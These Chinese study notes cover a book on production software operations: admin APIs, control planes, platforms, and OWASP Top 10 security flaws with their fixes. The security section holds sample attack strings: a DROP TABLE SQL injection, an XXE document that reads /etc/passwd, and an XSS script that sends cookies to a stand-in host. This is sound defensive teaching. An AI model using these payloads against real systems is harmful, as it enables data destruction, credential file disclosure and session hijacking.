> **最简单的方式是提供一个基于 HTTP 的 admin API。服务的每个实例在一个端口上监听这些请求。**
> **但是，这个端口必须与普通流量所用的端口不同 —— admin API 绝不能对公众开放！**
>
> - **HTTP API 为未来更高层次的自动化留了门。**
> - **一开始用 cURL 或任何其他 HTTP 客户端去戳这个 admin API 就好。**
> - **如果这个 API 恰好用 Open API 格式描述，那么 Swagger UI 会免费送你一个 GUI。**

> [!warning] 规模变大后：命令队列（command queue）
> 在更大规模下，**简单脚本去逐个调用 admin API 可能就不够了**。一方面，**调用每个实例的 API 要花时间**：**假设每次 API 调用只要四分之一秒完成，那么遍历 500 个实例的机群要花两分钟。**
> **而且这还假设所有实例都活着且正常响应。更可能的情况是：那个循环调用 API 的脚本会在中途卡住，因为某个实例不响应。**
>
> **那就是该建"命令队列"的时候了**：这是一个**所有实例都能监听的共享消息队列或 pub/sub 总线**，admin 工具发出命令，实例随后执行。
>
> **但要小心！有了命令队列，制造一次 dogpile 就更容易了。**
> - **通常一个好的做法是：让每个实例加一点随机延迟，把它们稍微分散开。**
> - **识别出"波次（waves）"或"帮派（gangs）"也有帮助**：于是一条命令可以先瞄准 "wave 1"，几分钟后再是 "wave 2" 和 "wave 3"。

**Scriptable Interfaces（p211）**

> [!warning] Admin GUI：演示时很炫，生产里是噩梦
> **admin GUI 演示起来非常好看。不幸的是，它们在生产中是噩梦。GUI 的主要问题是所有那些点击。鼠标不容易被脚本化** —— 运维人员不得不求助于 **Watir 或 RoboForm 这类 GUI 测试工具**来自动化它们。
>
> **GUI 拖慢运维，因为它强迫管理员在每次需要时对每一个服务或实例（可能有很多）重复同样的手工流程。**
>
> 例：作者做过的一个订单管理系统，它的**干净停机序列需要在六台不同的服务器上各自点击——并等待几分钟**。**猜猜那个干净停机序列被遵守的频率有多高？在一个一小时的变更窗口里，没人能负担得起把一半时间花在等 GUI 上。**
>
> **净结果是：GUI 作为长期生产运维的管理界面是糟糕的。对长期运维最好的界面是命令行。有了命令行，运维人员就能轻松搭建起一套由脚本、日志和自动化动作组成的"脚手架"来让你的软件保持健康。**

**Remember This（p211）**

> [!tip] 控制平面的取舍速记
> **对控制平面软件感到兴奋很容易。博客文章和 Hacker News 总会怂恿你造更多。但永远要把运维成本放在心上。你造的任何东西，要么被维护，要么被拆掉。选择适合你团队规模和你的工作负载规模的选项。**
>
> **优先级顺序：**
> 1. **从可见性（visibility）开始。** 用日志、追踪和指标创造透明性。**采集并索引日志以寻找普遍模式** —— 这也**把日志从机器上搬走，以便当机器或实例失败时做事后分析**。
> 2. **用配置、供给和部署服务来获得对更大或更动态系统的杠杆。** 你越走向短暂（ephemeral）的机器，就越需要这些。**这条通往生产的流水线不只是一组开发工具 —— 它是开发者用来创造价值的那个生产环境。要用对待任何其他生产环境一样的用心对待它。**
> 3. **一旦系统（多少）稳定下来、问题可见了，再构建控制机制。** 这些应该给你比"重新配置并重启实例"更精确的控制。**部署在长期存活机器上的大型系统，比高度动态的环境更能从控制机制中获益。**

#### 10.9 The Platform Players（p212）

> [!abstract] 两个极端：自己拼 vs 用现成平台
> 到目前为止我们看到的方案都属于 **"some assembly required"（需要自行组装）**：**你可以增量地采用它们，并推迟承诺。**
> **但"可选性（optionality）是有代价的"——因为你最终会花时间和资源去把不同的部件接通（plumbing together）。** 例如：
> - 一个**基础却令人沮丧**的方面：**让所有认证和基于角色的授权系统协同工作**；
> - 另一个常见的绊脚石：**集成各组件的监控以提供统一视图**。
>
> **在集成光谱的另一端，是那些"平台玩家"。**
>
> **平台之于数据中心，就像操作系统之于个人电脑。** 它**抽象底层基础设施**并**呈现一个更友好的编程模型**；它**管理资源并调度任务，只不过是跨多台计算机**；**一个平台提供了"它的各个部件会协调一致地工作"的保证。**

> [!info] 写作时的主要竞争者（作者提醒：这个群体在持续排列组合）
> **Google 的 Kubernetes、Apache 的 Mesos、CloudFoundry、以及 Docker 的 "Swarm Mode"。** 很可能有**一个或多个新的玩家**会在本书付印前出现。

> [!note] 平台 vs 云厂商：一个区分性特征在于"位置（location）"
> **有了这些平台，软件可以安装在任何位置：你自己的机房、托管设施、或者公有云之上。**
>
> **一个大组织里的单个团队部署自己的监控框架是相对容易的。但平台不是这种情况 —— 它们本身就需要照看和喂养（care and feeding）。** 更可能的情况是，**组织里的一个大群体**会迁移到某个预制平台上。**这也意味着单个团队大概没有能力或权限去建自己的平台**（**而且那样做也不具成本效益，因为你需要把支持成本摊销到更多团队上才划得来**）。

> [!tip] 采用就彻底采用
> 当这些平台工作良好时，**部署服务会是一种惊人顺畅的体验** —— **一条命令就能把一个 JAR 文件或 Python 项目连同它的运行时打包起来，构建出一个虚拟机或容器镜像，运行它，并为你设置好 DNS。**
>
> **如果你要采用其中一个平台，就应该真正地拥抱它。保持一臂之遥地使用它是没有意义的。别试图去包装它的 API 或提供你自己的一套脚本。你在平台上投入很多，那就从中得到最多的东西！**

#### 10.10 The Shopping List（p213）

> [!note] 本章逐步引入了很多活动部件，这里是一份清单。**记住：不是每个组织都需要这份清单上的每一样。对每一项都要做成本/收益取舍的判断。**
>
> - **Log collection and search**（日志采集与搜索）
> - **Metrics collection and visualization**（指标采集与可视化）
> - **Deployment**（部署）
> - **Configuration service**（配置服务）
> - **Instance placement**（实例放置）
> - **Instance and system visualization**（实例与系统可视化）
> - **Scheduling**（调度）
> - **IP, overlay network, firewall, and route management**（IP、overlay 网络、防火墙与路由管理）
> - **Autoscaler**（自动伸缩器）
> - **Alerting and notification**（告警与通知）

#### 10.11 Wrapping Up（p213）

> [!abstract] 小结与过渡到安全
> **每一个解决方案都会制造新的问题。随着我们的系统纵向扩展又横向扩展，我们把一切都虚拟化了。工作负载跑在容器和 VM 上、跑在一个或多个云上、也跑在物理数据中心里。仅仅是对这个分布广泛的庞然大物保持关注，就需要新的工具和技术。**
>
> 我们看到了如何在整个系统上创造可见性，从而回答两个根本问题：**用户是否获得了良好的体验？系统是否在产生我们想要的经济价值？** 为了回答它们，**我们需要跨实例和跨服务采集信息；我们需要追踪工具来理解瓶颈、抑制因素和故障点存在于何处。**
>
> **一旦我们知道了整个系统在发生什么，我们还需要干预的手段。控制系统和配置服务让我们能指示运行中的实例改变行为。调度和部署工具让我们能随着内部与外部环境的变化，动态地改变实例的组合（assortment）。**
>
> **在所有这些服务中，我们必须明白：自动化让一切都变快。它也缺乏人类的判断力，所以当事情出错时，它们错得非常快。我们需要把安全机制构建进自动化本身。**
>
> **我们对"为生产而设计"的各层所做的整体旅程已接近尾声。只剩下最后一个领域要看：**安全**。**

---

### 第 11 章 Security（p215）

> [!abstract] 开篇：安全不是调料
> **糟糕的安全实践会伤害你的组织以及许多其他组织。** 你的公司可能**因欺诈或勒索遭受直接损失**。这个损失还会**被修复成本、客户赔偿、监管罚款和声誉损失放大。个人会丢掉工作，上至 CEO 也不例外。**

> [!warning] 三个量级惊人的真实事件（2017 年）
> | 事件 | 规模 |
> |---|---|
> | **WannaCry 勒索软件（2017）** | 影响**超过 70 个国家**，击中办公电脑、地铁显示屏和医院。**英国 NHS 受创尤其严重**，导致 **X 光检查被取消、卒中中心关闭、手术被推迟——它把生命置于风险之中。** |
> | **Equifax（2017）** | 披露 **1.455 亿**美国消费者的身份信息被盗 |
> | **Yahoo!（同年）** | 宣布 **30 亿**Yahoo! 账户被盗 |
>
> 作者吐槽：**我们可能得发现外星生命，才能让这个数量级再上一个台阶。**

> [!note] 系统入侵不总是"提取数据"，有时是"植入数据"
> **有时它们是关于植入数据，比如伪造身份或运输单据。这类活动可能促成了 2013 年加州的"坚果盗窃危机"。**
>
> **安全必须是烘焙进去的（baked in）。它不是最后撒在系统上的调料。即使你的公司有专门的安全团队，你也不能免责 —— 你依然有责任保护你的客户和你的公司。**

#### 11.1 The OWASP Top 10（p216）

> [!abstract] OWASP 是什么
> **自 2001 年起，OWASP 基金会（Open Web Application Security Project）一直在编目应用安全事件与漏洞。** 其成员组织贡献**来自真实攻击的数据**，所以**这些是真实的教训，而不是"假如会怎样"。**
>
> **OWASP Top 10 代表了对最关键的 Web 应用安全缺陷的共识，每三到四年更新一次。** OWASP 计划在 2017 年发布更新版清单。**当时仍有大量争论，所以这里基于 "Release Candidate 1" 的清单可能不是最终被采纳的那份**（甚至可能变成 2018 年更新版）。**这恰恰说明：在安全这件事上，你永远不能停止担忧。**

> [!info] 复习提醒（按红线如实标注版本差异）
> 本章采用的是 **OWASP Top 10 2017 的 Release Candidate 1**，它与后来正式发布的 **2017 最终版并不一致**。本章的条目是：
> **① Injection ② Broken Authentication and Session Management ③ Cross-Site Scripting ④ Broken Access Control ⑤ Security Misconfiguration ⑥ Sensitive Data Exposure ⑦ Insufficient Attack Protection ⑧ Cross-Site Request Forgery ⑨ Using Components with Known Vulnerabilities ⑩ Underprotected APIs**。
> **正式版 2017 引入了 XXE、Insecure Deserialization、Insufficient Logging & Monitoring，并移除了 Insufficient Attack Protection 与 Underprotected APIs。** 复习时请以本章的 RC1 为准理解作者的论点，同时用最新清单对照你的实际系统。

**① Injection（p216）**

**定义**：**"注入"是对一个解析器或解释器的攻击，它依赖用户提供的输入。** 经典例子是 **SQL 注入**——**普通的用户输入被精心构造，把一条 SQL 语句变成多条**。这就是 **"Little Bobby Tables" 攻击**（那幅经典的 XKCD 漫画：学校管理员问这个角色的儿子是不是真的叫 `Robert'); DROP TABLE Students;--`）。

**原理拆解**：如果应用**用字符串拼接来构造查询**，那么数据库会看到一个提前出现的 `');` 序列，用来终止应用本来真正想做的那条查询；接下来就是**干脏活的破坏性 `DROP TABLE` 语句**；**末尾的双连字符表示注释**，让数据库忽略输入的剩余部分（原查询剩下的东西）。

> [!warning] 这个年头 SQL 注入没有任何借口
> **它发生在代码把字符串敲打到一起（bashing strings together）来构造查询的时候。但每一个 SQL 库都允许在查询串里使用占位符（placeholders）。**
>
> ```java
> // Vulnerable to injection
> String query = "SELECT * FROM STUDENT WHERE NAME = '" + name + "';"
> ```
>
> ```java
> // Better
> String query = "SELECT * FROM STUDENT WHERE NAME = ?;"
> PreparedStatement stmt = connection.prepareStatement(query);
> stmt.setString(1, name);
> ResultSet results = stmt.executeQuery();
> ```

> [!note] 其他数据库与 XML 同样脆弱
> **一般而言，如果一个服务靠拼接字符串来构造查询，而这些字符串中任何一个来自用户，那这个服务就是脆弱的。**
> **注意："来自用户"不只意味着输入刚刚通过 HTTP 请求到达 —— 来自数据库的数据最初也可能源自用户。**
>
> **XML 外部实体（XXE）注入**：XML 允许任何文档定义新实体。文档还可以在 **DTD（文档类型声明）**里指定 **"外部实体"（external entities）**，它们**像 "include" 语句一样工作**：XML 解析器会用从关联 URL 收到的内容替换外部实体的出现。
>
> ```xml
> <?xml version="1.0" encoding="ISO-8859-1"?>
> <!DOCTYPE foo [
> <!ELEMENT foo ANY >
> <!ENTITY xxe SYSTEM "file:///etc/passwd" >]><foo>&xxe;</foo>
> ```
>
> **攻击者会把这份文档提交给一个暴露的 API。** 显然它对那个 API 做不了什么有用的事；**攻击者寄望的是：端点的错误响应里会包含那个被展开了外部实体的冒犯性输入。**
>
> **大多数 XML 解析器默认对 XXE 注入是脆弱的。你需要把它们配置成安全的。不，答案不是你自己用正则表达式去解析 XML！**

> [!tip] 历史地位
> **SQL 注入和 XXE 只是用户输入能腐蚀你的服务的众多方式中的两种。** 格式化字符串攻击、"Eval injection"、XPATH 注入……
> **注入攻击自 2010 年起一直占据 OWASP Top 10 的第一名。在那之前它排第二。别让自己成为它的猎物。**

**② Broken Authentication and Session Management（p218）**

认证与会话管理涵盖大量问题：**可以明显到把会话 ID 放进 URL，也可以微妙到在你的用户库里存未加盐（unsalted）的密码。**（**如果你的用户库存了没有哈希或加密的密码，请现在就停止阅读去修好它。**）

> [!warning] 会话 ID 放在 URL 里：一个真实的自伤案例
> **曾经有一段时间，用 URL 和超链接上的查询参数来携带会话 ID 是常见的做法。那些会话 ID 不仅对每一个交换机、路由器和代理服务器可见，对人类也可见。任何从浏览器复制粘贴一个链接的人，都会无意间把自己的会话分享给邮件收件人和聊天机器人。**
>
> **一家电子产品零售商曾经遭遇一次壮观（spectacular）的宕机**：一封特价邮件被发给数万人，**邮件里包含一个深链到商品页的链接，而那个链接里带着营销人员的会话 ID**。数千名随机用户尝试使用同一个会话。**宕机的原因是：每一台前端服务器都试图独占（take exclusive ownership）那个会话。**
>
> **这类事情的通用术语是"session hijacking（会话劫持）"（以区别于卡车劫持）。** 在这个零售商的案例里那是自伤。但**任何明文会话 ID 都能被嗅探和复制**——攻击者获得用户会话的控制权。**运气好的话只有那个用户受影响**（可能成为身份盗用或欺诈的受害者）；**运气不好的话，被劫持的会话可能属于一个正在通过 Web GUI 工作的管理员。**

> [!note] 会话相关的四种攻击
> | 攻击 | 机制 |
> |---|---|
> | **Session hijacking（会话劫持）** | 会话 ID 明文可见时最容易；**即使会话 ID 嵌在 cookie 里也可能发生**；也可以通过 **XSS** 攻破 |
> | **Session fixation（会话固定）** | 攻击者先去目标应用**领一个合法的会话 ID**，然后**把这个带攻击者会话 ID 的链接提供给受害者**（可通过客户端脚本或设置 cookie 的 META 标签等方式）。**接收方应用接受了受害者带来的这个会话 ID，并在该会话中生成响应。从此受害者使用的会话，攻击者随时都能访问。** 攻击者**期待用户去认证这个会话**——一旦认证，受害者和攻击者都获得了完全访问权限 |
> | **Session prediction（会话预测）** | 如果**会话 ID 由任何可预测的过程生成**，攻击者就能**猜出或算出**某个用户的会话 ID。**任何基于用户自身数据的会话 ID 都绝对处于风险之中。顺序（sequential）会话 ID 是这里最糟糕的选择。** 但**一个会话 ID 看起来随机并不意味着它真的随机**——它可能可预测但不是顺序的。**服务器用来生成 ID 的任何算法，攻击者大概也能下载到**（多半是开源的） |

> [!tip] OWASP 关于会话 ID 的六条指南
> 1. **使用长的、熵很大的会话 ID。**
> 2. **用具有良好密码学性质的伪随机数生成器（PRNG）生成会话 ID。你的语言内置的 `rand()` 函数大概不是。**
> 3. **防护 XSS**，避免脚本执行泄露会话 ID。
> 4. **当用户认证时，生成一个新的会话 ID。** 这样即使发生了会话固定攻击，**攻击者也无法访问用户账户**。
> 5. **使用你平台内置的会话管理特性** —— 它们已经针对许多这类攻击做了加固。**但要跟上安全补丁和版本**：**太多系统跑着带有已知漏洞的过时版本。**
> 6. **用 cookie 交换会话 ID。不要通过其他机制接受会话 ID。** 有些服务器会在 cookie 里发出会话 ID，却**仍然通过查询参数接受它们 —— 把那个关掉。**

> [!warning] 凭据：最常见的问题仍然是最简单的那个 —— 明文传输凭据
> 它源于两个有毒的开发实践：
> 1. **TLS 证书难用且容易装错**，这意味着**大多数开发者从未在生产服务器里处理过证书或证书链**。格式太多，"神秘"问题太多。
> 2. **大多数开发工具和运行时把配置信任库（trust store）留给用户自己去做。**（诚实点：你能写出一条对一个使用自签名证书的开发服务器做 TLS 安全调用的 cURL 命令吗？）
>
> 结果就是：**我们经常写出用 HTTP 而不是 HTTPS 的 Web 服务。**
>
> **希望仍在：Let's Encrypt 有希望让证书更容易获取和在 Web 服务器中使用。云和 PaaS 玩家正在把证书管理和 TLS 构建进他们的平台。**
>
> **大型企业可能推出基于 Kerberos 的系统，桥接到他们的活动目录服务。如果这句话对你有意义，那么恭喜你！你是安全意识开发者中的前 10%！（来颗杏仁！当然，除非你过敏。）** 大多数情况下，**会有一两个人琢磨出一个配方让它在你的世界里工作，然后其他所有人复制粘贴那段让安全基础设施高兴的代码。**

> [!abstract] 认证：边界消失了
> **"认证"意味着我们验证调用方的身份。调用方是他/她所声称的那个人吗？** 面向用户的应用里可能是一个人；对外部 API 而言可能是另一家公司。**内部服务也需要认证它们的调用方。**
>
> **在旧世界里，我们使用"派壳（pie crust）"式防御：你必须通过认证才能跨越边界，但"派"里面的服务可以彼此自由调用。今天的边界远没有那么清晰，所以我们需要在任何地方都考虑认证。不要基于来源 IP 地址信任调用，因为那些地址可以被伪造。**

> [!tip] 处理凭据的 do's and don'ts
> - **别把密码存在你的数据库里。**
> - **永远不要在"忘记密码"流程里把密码邮件发给用户。**
> - **要对密码应用强哈希算法。使用"盐（salt）"**——一些加到密码上的随机数据，让字典攻击更难。
> - **允许用户输入过长的密码。**
> - **允许用户把密码粘贴进 GUI。**
> - **要计划在未来的某个时间点对密码重新哈希（rehashing）。** 我们必须不断提升哈希算法的强度。**确保你也能更换盐。**
> - **不允许攻击者进行无限次认证尝试。**

> [!question] 关于"允许几次认证尝试"的一个反直觉提醒
> **人们本能地想把它限制为三次尝试就锁定账户。**
> **麻烦在于：我们大多数人都有多个设备，上面的应用可以自动重试认证好几次。** 用户**通过 Web 界面改了密码，但你的移动应用还在用旧密码反复尝试登录**，就因为这样把用户锁在外面，**是很不友好的**。

> [!note] 第一方 vs 第三方认证
> - **第一方认证**：**权威方（authority，也就是我们）**保存一个凭据数据库。**主体（principal，声称拥有某个身份的调用方）提供凭据，权威方对照数据库检查。凭据匹配，权威方就接受该主体的那个身份。**
> - **第三方认证**：**主体出示一份它从别的权威方获得的"证明（proof）"。我们的系统可以检查该证明，确认它只可能由那个权威方签发。** 当然这**依赖于事先交换过一些秘密信息**（例如我们的服务持有权威方用来签名其证明的那个密钥对的**公钥**）。**第二个同样重要的检查是：该证明没有被攻击者截获并冒用。**
>
> **Kerberos、NTLM 和 OAuth 都是第三方认证系统。**

**③ Cross-Site Scripting（p221）**

**XSS 发生在一个服务把用户输入直接渲染进 HTML 而没有做输入转义（input escaping）时。** 它与注入攻击相关：**两者都利用了"我们用普通字符序列来表示结构化数据"这一点，通过提供提前出现的分隔符和不受欢迎的命令来达成目的。**

```java
// Don't do this.
String queryBox = "<input type='text' value='" +
request.getParameter("search") +
// XSS happens here.
"' />";
```

攻击者可以用这个恶意查询串发起一次搜索（为适应页面做了折行）：

```
'><script>document.location='http://www.example.com/capture?id='+
document.cookie</script>'
```

服务器插入该字符串后，结果 HTML 看起来是（同样折行）：

```html
<input type='text' value=''>
<script>document.location='http://www.example.com/capture?id='+
document.cookie</script>'' />
```

> [!warning] 为什么这很危险
> 这确实是**畸形的 HTML，但浏览器对此相当宽容**。当客户端浏览器碰到中间那个 script 标签时，**它会带着用户的 cookie 作为参数向 www.example.com 发起一个请求，从而让攻击者劫持用户的会话。**

> [!note] 三个常被忽略的要点
> 1. **这不只是服务端渲染的问题。许多前端应用发起服务调用后，把内容直接放进 DOM 而不做转义 —— 这些客户端一样脆弱。**
> 2. **有一整类注入攻击瞄准管理员或客服 GUI。** 例如客户可能用一个"联系我们"表单**填入一堆嵌入 JavaScript 的恶意数据**；当**一个高权限用户调出那条记录时，JavaScript 就在管理员的浏览器上执行了**——**可能是几小时、几天或几周之后**。有些注入攻击**瞄准日志查看器**：把恶意数据放进日志字符串，**如果日志查看器没有做好 HTML 转义，它会以运行查看器的用户（通常是 admin）的权限执行代码**。
> 3. **自动化扫描工具能很快找到 XSS 缺陷。它们提交带准随机数据的表单，看它什么时候被不加转义地回显到输出页。预期在毫秒级就会出现一个 exploit。**
>
> **XSS 还可以被用来把你的系统"征召"去攻击别人**：攻击者把脚本注入你的系统，然后它**在你的用户浏览器上执行，去攻击一个完全不同的第三方。群体免疫（herd immunity）对阻止 XSS 至关重要。**

> [!tip] 底线与次级教训
> **底线：永远不要信任输入。进来时清洗（scrub），出去时转义（escape）。**
> - Java 开发者应使用 **OWASP 的 Java Encoder Project**；每个人都应该读 **XSS Prevention Cheat Sheet**。
>
> **次级教训：不要靠把字符串砸到一起（smashing strings together）来构造结构化数据。找一个会自动转义一切的 HTML 生成库，并强迫你"好好请求"才能做不安全的事。**

**④ Broken Access Control（p222）**

**失效的访问控制指的是允许攻击者访问他们本不该访问的数据的应用问题**，这包括**其他用户的数据**，也包括**系统级数据，比如口令文件**。

> [!warning] 常见形式：直接对象访问（direct object access）
> **这发生在 URL 里包含类似数据库 ID 这样的查询参数时。攻击者看到查询参数里的 ID，就开始探测其他数字。由于数据库 ID 是顺序分配的，攻击者很容易扫出其他有意思的数据。**
>
> 例：假设一个仓储管理系统用客户 ID 来显示发货报告，**攻击者可以开始尝试其他客户 ID，看看有什么货物在运输途中。**

**解法有两部分：**

> [!tip] A. 降低 URL 探测的价值（Deter URL Probing）
> 1. **不要在 URL 里用数据库 ID。** 我们可以**生成唯一但不连续的标识符**用在 URL 里，这样攻击者可以探测 ID 空间，但**找到有意思结果的概率很低**。
> 2. **使用一个会话敏感的通用 URL**。例如用 `http://www.example.com/users/me` 而不是 `http://www.example.com/users/1023`。攻击者可以用很多值替换 "me" 试，**但看不到任何别人的私有数据**。
> 3. **使用会话范围的"随机 ID → 真实 ID"映射**。这**用更多内存，但避免了为随机化 ID 所需的额外存储**：当用户请求 `http://www.example.com/profiles/1990523` 时，服务在会话范围的映射里查这个数字；存在就取底层对象（多半从缓存），不存在就返回 **404**。
>    **两个缺点：① 服务必须把所有响应 URL 都填上随机分配的标识符；② 链接不能跨会话持久 —— 这违反了 REST 原则。**

> [!warning] B. 对对象做授权检查（Authorize Access to Objects）
> **直接对象访问问题发生的根本原因是：我们的服务把"拥有一个 URL"和"被允许访问资源"混为一谈了。调用方可能通过嗅探、钓鱼或探测而拥有许多他们本不该被允许访问的 URL。**
>
> **如果一个资源只应被发给被授权的调用方，你的服务必须在每一次请求上都做那个检查。** 你可能以为某个 URL 只能由一个安全的服务生成，**但那从来不是事实 —— URL 只是文本字符串，任何人都能造出他们想要的任何 URL！**

> [!warning] 一个极微妙的信息泄露：404 vs 403
> 假设你的服务对**不存在的资源**返回 **"404 Not Found"**，但对**存在但未授权的资源**返回 **"403 Authentication Required"**。**那意味着你的服务在泄露"哪些资源存在、哪些不存在"的信息。**
>
> - 假设这些资源是"按 ID 的客户"。攻击者可以请求 customer 1、2、3……**当响应从 403 变成 404 时，他们就找到了你的客户基数（customer base）的大小。** 看到这个数字逐月变化**可能非常有意思**。
> - 或者，攻击者可以用**从网上收集来的不同邮箱地址探测你的登录服务**。**403 意味着"是的，那是我的客户"，而 404 意味着"从没听说过他们"。**
>
> > **经验法则：如果一个调用方没有被授权看到某个资源的内容，那就应该表现得好像这个资源根本不存在。**

> [!warning] 目录遍历（directory traversal）与文件上传
> **另一种访问控制失效导致目录遍历攻击**：只要调用方提供的输入被用来构造文件名，就可能发生。**调用方提供一个带一个或多个 `../`（Unix）或 `..\`（Windows）的参数**，服务把它与某个基目录拼接，**最终打开了预期位置之外的文件（又是字符串拼接！）**。**只要几次请求，调用方就能找到通往主机口令文件的路。**
>
> **更糟的是，当请求涉及文件上传时，调用方可以覆盖服务被允许修改的任何文件**（**又一个不要以 root 运行的理由！**）。**你的应用可能以为自己在保存用户的头像，实际上却在往文件系统里写一个恶意的可执行文件。**
>
> **处理文件上传的唯一安全方式：把客户端的文件名当作一个任意字符串，存进数据库字段。不要用请求里的文件名构造路径。为真实文件名生成一个唯一的随机 key，并在数据库里把它与用户指定的名字关联起来。** 这样**文件系统里的名字就始终在你的服务控制之下，且不包含任何外部输入作为其一部分**。
>
> **目录遍历可能很微妙、很难从输入里清洗掉。CWE-22 条目展示了好几种失败的防护尝试 —— 幸运的是，它也展示了如何防止它。**

**⑤ Security Misconfiguration（p225）**

> [!question] 你有多少次输入过 "admin/admin" 作为登录？
> 这可能看起来荒谬，但**默认口令是一个严重的问题。攻击者就是通过使用开箱即用的默认 admin 登录进入了应用、网络设备和数据库的**。这只是安全配置错误的一种。
>
> **安全配置错误通常表现为"遗漏"（omission）的形式：服务器默认启用了不需要的功能。我们忘了（或不知道）去禁用它们，从而留下了一个未配置、未监控的入口。**

> [!warning] 五类必须排查的配置错误
> 1. **Admin 控制台**：**把它们找出来，强制良好的口令卫生。绝不允许生产服务器上存在默认口令。**
> 2. **容器镜像**：**用警惕的眼光看容器，尤其是当你构建在一个"内含应用"的镜像之上时。基础 OS 镜像不该有服务器在跑，但常见的捆绑包里包含 Redis、Mongo、Postgres、ZooKeeper 等服务器 —— 它们都有自己的认证机制和默认 admin 口令。**
> 3. **服务器监听范围过广**（首次出现于 Programming for Multiple Networks, p145）：**把内部流量分到独立的 NIC 上与面向公网的流量分开，能立刻提升信息安全性。安全专业人士谈"攻击面（attack surface）"，指攻击者可达的所有 IP 地址、端口和协议的总和。把那些管理接口分出去以缩小攻击面。这在云环境里尤其容易 —— 另一个接口只是一次 API 调用的距离。**
> 4. **示例应用（sample applications）**：**有些服务器自带安全防护差得惊人、且可能过时很久的示例应用。把示例应用放进生产永远没有理由 —— 但它确实发生了。一旦放在那里，示例应用永远不会被打补丁。它们是暴露的攻击面的一部分。示例应用广为人知、在野外容易找到，针对它们已知缺陷构造攻击很容易。**
> 5. **共享管理员账号**：**确保每位管理员使用个人账号，而不是一个组账号。** 顺便**给那些管理性和内部调用加上一些日志** —— **如果不出别的，你会成为少数几个能看到审计员微笑的人之一。**

> [!info] 真实案例：2017 年初 MongoDB 被绑架事件
> **整个世界在 2017 年初收到了一记生动的警钟：超过 20,000 个 MongoDB 安装被劫持为人质。这些数据库使用默认凭据，并被暴露在 Internet 上。攻击者拿走数据、清空数据库，并替换为索要比特币的要求。**
>
> （注意：**MongoDB 这家公司有一份周密的安全加固指南；不幸的是，当时的默认安装是不安全的。**）
>
> > **记住：安装脚本是安装的第一步，不是最后一步。**

**⑥ Sensitive Data Exposure（p226）**

> [!abstract] 这是"大的那一项"
> **信用卡（Equifax！）、医疗记录、保险档案、采购数据、电子邮件（Yahoo!）**——**所有人们能从你这里偷走或用来对付你的有价值的东西**，**那些会上头条、会引来传票的东西。这就是 OWASP 所说的"敏感数据"。"暴露"这部分大概是不言自明的。**
>
> **"暴露"并不意味着黑客攻破了你的加密。黑客不会攻击你的强点。他们寻找你外壳上的裂纹。**
> 它可以简单到**一台员工被偷的笔记本电脑，里面有一份含数据库导出的电子表格**；也可能**你的系统在边缘使用 TLS，但内部用明文 HTTP 的 REST —— 又一个"派壳"。攻击者可以嗅探网络来收集凭据和载荷数据。**

> [!tip] 六条避免上头条的准则
> 1. **不要存储你不需要的敏感信息。在零售业，使用你的支付提供商提供的信用卡 tokenizer。**
> 2. **使用 HTTP Strict Transport Security（HSTS）**。这是**比 "HTTPS-first" 更进一步**——**它阻止客户端协商降级到不安全的协议**。
> 3. **停止使用 SHA-1。就是别用了。它已经不够了。**
> 4. **永远不要明文存储口令。** 读 **OWASP 的 Password Storage Cheat Sheet**，了解哈希算法和良好的加盐方式。
> 5. **确保敏感数据在数据库里是加密的。这很痛苦，但必要。**
> 6. **基于用户的授权来解密数据，而不是基于服务器的授权。**

> [!note] 密钥管理：KMS 与 Vault
> - **AWS Key Management Service（KMS）**：如果你在 AWS 云上可以考虑。**KMS 创建并管理主密钥（master keys）**。应用可以请求**数据加密密钥**，用来加密或解密数据；**这些数据加密密钥本身又用一个"密钥加密密钥（key encryption key）"加密**。这有点递归，**但重点是：你不会把解密密钥到处乱放，让攻击者能取到**。
> - **HashiCorp 的 Vault**：如果你跑在自己的机房里可以考虑。**它管理的"秘密（secrets）"范围比 KMS 更广一些。**
>
> **无论你选哪个工具，都别试图跟它保持一臂之遥。把它作为一个整体安全开发流程的一部分充分使用。**

**⑦ Insufficient Attack Protection（p227）**

> [!abstract] 前提：永远假设攻击者已在防火墙之内
> 考虑一个受防火墙保护的生产服务。它应该是安全的吧？**悲哀的是，并非如此。我们必须始终假设攻击者对防火墙后面的其他机器拥有无限访问权限。他们可以发出任意请求 —— 既包括针对未授权数据的格式良好的请求，也包括旨在攻陷服务本身的畸形请求。**

> [!warning] 服务通常不做的事
> **服务通常不会按来源追踪非法请求。它们不会阻止发出过多坏请求的调用方。这让攻击程序可以持续发起调用**，要么探测弱点，要么抽取数据。
>
> **你的服务大概会检测到坏输入然后像一颗闭口的开心果一样拒绝它。这让攻击者可以自由地继续发请求。**
>
> **服务应该按来源主体（source principal）记录坏请求。日志采集工具（见 Logs and Stats, p204）可以把这些请求汇总起来发现模式。**

> [!tip] 三种防御手段
> 1. **黑名单而非白名单**：**给每个服务一份允许消费方的白名单大概不可行**（毕竟我们希望消费方能独立部署、不受集中控制）。**但我们可以给服务一份被禁止消费方的黑名单。** 这可以存为**证书吊销列表（CRL）**，或**按主体名存在你的认证系统里**（例如 Active Directory 名）。
> 2. **API Gateway**：**在这里是有用的防御。API 网关可以按调用方的 API key 阻止它们，也可以限制它们的请求速率。通常这有助于保住容量；在遭受攻击的情况下，它减慢了数据被攻陷的速率，从而限制了损害。**
> 3. **应用层防火墙（"layer 7" 防火墙）**：如果你的服务在你掌控的数据中心里，网络设备可能有帮助。**它们能检测并阻断可疑调用，也可以被加载已知攻击的签名来阻断探测。**

**⑧ Cross-Site Request Forgery（p228）**

**CSRF 过去比现在是个更大的问题。如今大多数 Web 框架自动包含了对它的防御。但外面还有大量老应用 —— 有些是脆弱的目标，另一些可以被当作"替死鬼（stooges）"使用。**

> [!warning] 攻击机制
> **一次 CSRF 攻击从另一个站点开始。攻击者用一个包含指向你系统链接的网页（用 JavaScript、CSS 或 HTML 实现）。当那个倒霉用户的浏览器访问你的系统时，你的系统以为这是来自该用户的有效请求。砰，你的用户被烤熟了。**
>
> **注意：用户的浏览器会发送所有惯常的 cookie，包括会话 cookie。仅仅因为用户看起来有一个已登录的会话，并不意味着这个请求是有意的。**

> [!tip] 三层防御
> 1. **首先确保你的站点不能被用来发起 CSRF 攻击。XSS 是一个常见陷阱**：如果攻击者能提交你未正确转义就显示的输入，**攻击者就能骗人们通过你的站点去查看它。别成为它的一部分！**
> 2. **确保有副作用的请求（如改密码、更新邮寄地址、下单）使用 anti-CSRF token。** 这是**你的系统在渲染表单时发出的、包含随机数据的额外字段**；**你的代码期望在用户提交表单时拿回同一个 token。如果 token 缺失或不匹配，说明请求是伪造的。** 如今大多数框架替你做了这件事，**但你可能需要在服务配置里启用 CSRF 防护**。
